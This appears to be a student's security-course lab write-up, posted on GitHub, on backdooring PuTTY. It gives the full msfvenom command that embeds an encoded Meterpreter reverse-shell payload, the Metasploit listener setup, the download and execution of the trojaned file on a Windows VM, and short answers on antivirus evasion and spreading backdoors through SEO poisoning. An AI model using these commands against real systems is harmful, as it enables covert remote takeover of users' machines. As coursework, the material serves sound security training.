## [😱Main DOC 😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-5-%E2%80%90-Initial-Access-and-Execution)

<img width="471" height="107" alt="image" src="https://github.com/user-attachments/assets/ddbddccd-a363-4596-81e3-4e84122a0e3f" />

# 🌲Steps🌲

## 🌹Kali🌹  
### ⚡1. Download several legitimate Windows executables you would use regularly (e.g., PuTTY, WinSCP, or apps from PortableApps.com)⚡
* PuTTy download
   * `wget http://the.earth.li/~sgtatham/putty/latest/x86/putty.exe`

<img width="539" height="458" alt="image" src="https://github.com/user-attachments/assets/836849a3-e7f0-469b-802d-2ecfd1ac3b5e" />

### ⚡ 2. Locate a resource on backdooring EXE files with msfvenom to understand the technique⚡
   * [Backdooring EXE Files](https://www.offsec.com/metasploit-unleashed/backdooring-exe-files/)

### ⚡3. Use msfvenom to embed a Meterpreter payload into the executable⚡
* Use msfvenom to inject a meterpreter reverse payload into our executable, encode it three times using shikata_ga_nai and save the backdoored file into our webroot directory.
   * `msfvenom -a x86 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=10.0.17.49 lport=4444 -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o puttyX.exe`
<img width="505" height="218" alt="image" src="https://github.com/user-attachments/assets/5167b84e-9d77-47f5-bcc2-2ed36b6b2bac" />


### ⚡4. Set up your Metasploit listener to receive the connection⚡
* Since we have selected a reverse meterpreter payload, we need to setup the exploit handler to handle the connection back to our attacking machine.
   * msf > `use exploit/multi/handler`
   * msf exploit(handler) > `set PAYLOAD windows/meterpreter/reverse_tcp`
   * msf exploit(handler) > `set LHOST 10.0.17.49`
   * msf exploit(handler) > `set LPORT 4444`
   * msf exploit(handler) > `exploit -j`
<img width="431" height="212" alt="image" src="https://github.com/user-attachments/assets/242c29ad-cc26-4430-b3ba-6f058faa9fe9" />


## 🌹Windows🌹  
### ⚡5. Execute the backdoored program on your Windows 10 VM⚡
* Curl it to your Windows machine:
   * `curl.exe http://10.0.17.49:8000/puttyX.exe -o puttyX.exe`
* Execute the backdoored putty:
   * `.\puttyX.exe`
<img width="470" height="77" alt="image" src="https://github.com/user-attachments/assets/7cbdfe12-f165-4f92-a96e-db8739d23ab2" />

***

<img width="414" height="73" alt="image" src="https://github.com/user-attachments/assets/8cf4572a-b68b-4c42-8474-0da24c8df0d5" />

***
<img width="416" height="364" alt="image" src="https://github.com/user-attachments/assets/fb8ea7a6-a8f2-4136-a497-98fd1f43d3f7" />


### ⚡6. Verify that a Meterpreter session is established⚡



### ⚡7. Verify that the original program still functions normally for the end user⚡



### ⚡8. Kill the session and restart the listener for subsequent tasks⚡




<img width="474" height="91" alt="image" src="https://github.com/user-attachments/assets/e27aab2a-c043-4b1e-92e5-1031036ce308" />

# 💯Submission 💯
<img width="476" height="222" alt="image" src="https://github.com/user-attachments/assets/a46bfa20-3f98-4f7c-9fe0-c44139df3a50" />

* Submit a video showing:
   * the Metasploit commands used to embed the payload, 
   * the Meterpreter session being established when executing the backdoored program, 
   * the original program still functions correctly (for example, if you backdoor putty, then show that it can still connect to an SSH server). 
   * an explanation of how this technique achieves persistence and evasion, and 
   * the MITRE ATT&CK technique ID. 

### ❓Questions to Answer❓
1. Why is it difficult for antivirus software to detect backdoored executables? 
   * It is difficult for antivirus software to detect backdoored executables because they blend very seamlessly into the real programs used. In this task, we see how easy it was for us to create a fake putty file that executes our malicious code on the target computer. 
2. How could an attacker distribute a backdoored executable at scale?
   * An attacker could distribute a backdoored executable at scale by using a technique called Search Engine Optimization (SEO) poisoning. This attack is occurs when a hacker manipulates search engine results so that malicious websites are pushed to the top of the page. 
3. What is the risk of using unsigned or unverified software from third-party sources?
   * The risk of using unsigned or unverified software from third party sources is that your device could be exposed to malicious executables, malware, viruses, and a lot of nasty things that could harm your device.
